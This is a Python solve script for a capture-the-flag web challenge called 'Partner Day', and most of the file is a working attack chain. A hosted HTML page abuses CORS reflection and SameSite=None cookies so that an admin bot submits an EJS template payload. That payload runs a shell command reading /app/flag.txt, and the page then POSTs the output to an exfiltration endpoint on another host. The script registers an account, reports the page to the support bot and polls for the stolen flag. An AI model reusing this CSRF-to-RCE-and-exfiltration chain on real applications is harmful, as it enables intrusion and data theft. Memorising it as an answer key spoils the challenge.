#!/usr/bin/env python3
"""Partner Day: CORS reflection + SameSite=None + support bot -> admin EJS render -> RCE -> exfil.
usage: python3 solve.py <instance-link>      (pip install requests)"""
import os, sys
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "common"))
import random, time
import gate, instance

PAGE = """<html><body><script>
fetch("https://app.mpp-ctf.local:3443/admin/templates/render", {{
  method: "POST", credentials: "include", headers: {{"Content-Type": "application/json"}},
  body: JSON.stringify({{template: "<%= process.mainModule.require(\\"child_process\\").execSync(\\"cat /app/flag.txt\\").toString() %>"}})
}}).then(r => r.text()).then(t => fetch("https://widget.app.mpp-ctf.local:5051/exfil/{xid}", {{method: "POST", body: t}}));
</script></body></html>"""


def main():
    if len(sys.argv) != 2:
        sys.exit(__doc__)
    portal = instance.web_lab(sys.argv[1], "nginx")
    sandbox = instance.web_lab(sys.argv[1], "sandbox")
    print(f"[*] portal: {portal}\n[*] sandbox: {sandbox}")
    s = gate.session(portal)
    print("[+] proof-of-work gate passed")
    s.post(f"{portal}/auth/register", data={"name": "pwn", "email": f"pwn{random.randint(10000, 99999)}@attacker.ctf",
                                            "password": "pwnpwnpwn"}, timeout=15).raise_for_status()
    print("[+] registered a partner account")

    xid = f"x{random.randint(100000, 999999)}"
    paste = s.post(f"{sandbox}/paste", data=PAGE.format(xid=xid), headers={"Content-Type": "text/plain"}, timeout=15).json()
    internal = f"https://widget.app.mpp-ctf.local:5051{paste['url']}"
    print(f"[+] exploit page hosted on the sandbox; internal address {internal}")

    for attempt in range(4):                       # the support bot needs ~20 s after the lab starts
        s.post(f"{portal}/support/report", data={"url": internal}, timeout=30).raise_for_status()
        print("[+] reported the page to support; waiting for the admin bot ...")
        for _ in range(30):
            time.sleep(1)
            items = s.get(f"{sandbox}/exfil/{xid}", timeout=15).json().get("items", [])
            flag = items and instance.flag_in(items[-1]["body"])
            if flag:
                print(f"[+] flag: {flag}")
                return
    sys.exit("[-] the bot never delivered (is the lab just starting? try again in a minute)")


if __name__ == "__main__":
    main()
